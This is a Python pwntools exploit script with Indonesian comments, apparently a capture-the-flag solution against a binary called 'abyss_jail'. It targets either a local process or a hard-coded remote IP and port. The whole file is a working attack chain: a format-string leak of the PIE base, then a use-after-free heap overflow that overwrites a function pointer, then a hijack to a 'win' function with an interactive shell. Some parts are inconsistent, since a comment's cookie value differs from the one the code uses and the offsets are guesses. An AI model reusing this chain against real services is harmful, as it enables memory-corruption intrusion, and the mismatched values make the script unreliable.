#!/usr/bin/env python3
from pwn import *

exe = './abyss_jail'
elf = context.binary = ELF(exe, checksec=False)
context.log_level = 'info'

host = '178.128.24.96'
port = 342

def start():
    if args.REMOTE:
        return remote(host, port)
    else:
        return process(exe)

io = start()

# =========================================================
#             STEP 1: LEAK PIE BASE (DYNAMICAL)
# =========================================================
log.info("Step 1: Mencari alamat PIE di stack...")

# Kita kirim 40 %p untuk memastikan kita menemukan alamat Code (0x5... atau 0x6...)
io.sendlineafter(b"nickname:\n", b".".join([b"%p"] * 40))
io.recvuntil(b"hello,\n")
leak_data = io.recvline().decode().strip().split('.')

leaked_addr = 0
for i, addr_str in enumerate(leak_data):
    if addr_str.startswith('0x5') or addr_str.startswith('0x6'):
        # Kita cari yang offset belakangnya mirip dengan leak lokal (0x...040)
        if addr_str.endswith('040') or addr_str.endswith('240'): 
            leaked_addr = int(addr_str, 16)
            log.success(f"Ditemukan PIE leak di Index {i+1}: {hex(leaked_addr)}")
            break

if leaked_addr == 0:
    log.error("Gagal menemukan leak PIE! Coba jalankan manual 'nc' dan cari alamat 0x5...")

# Kalkulasi base (Sesuaikan offset jika perlu, biasanya 0x2040 atau 0x1240)
# Jika leak berakhir 040, biasanya offsetnya 0x2040 (csu_init) atau 0x1040
# Kita gunakan logika: (Alamat & ~0xfff) untuk mencari base sementara jika offset tidak pasti
pie_base = leaked_addr - 0x2040 
win_func = pie_base + 0x1970 

log.info(f"PIE Base    : {hex(pie_base)}")
log.info(f"Win Function: {hex(win_func)}")

# =========================================================
#             STEP 2: EXPLOIT UAF & HEAP OVERFLOW
# =========================================================
log.info("Step 2: Melakukan Heap Overflow...")

def add_note(idx, content):
    io.sendlineafter(b"> ", b"1")
    io.sendlineafter(b"index:", str(idx).encode())
    io.sendafter(b"content:", content)

def delete_note(idx):
    io.sendlineafter(b"> ", b"3")
    io.sendlineafter(b"index:", str(idx).encode())

def edit_note(idx, content):
    io.sendlineafter(b"> ", b"2")
    io.sendlineafter(b"index:", str(idx).encode())
    io.sendafter(b"new content:", content)

add_note(0, b"nakamura")
delete_note(0)

# FIX COOKIE: 1384787474431982270 == 0x133713371337133e
# Coba win + 0 dulu, jika crash baru coba win + 4 atau + 5
# win_func = pie_base + 0x1970
cookie = 0x1337c0defeedbabe
win_func = pie_base + 0x1970 + 0 

payload = b"A" * 64
payload += p64(win_func)
payload += p64(cookie)


edit_note(0, payload)

# =========================================================
#             STEP 3: TRIGGER & INTERACTIVE
# =========================================================
log.info("Step 3: Memanggil fungsi win...")
io.sendlineafter(b"> ", b"4")
io.sendlineafter(b"index:", b"0")

io.interactive()
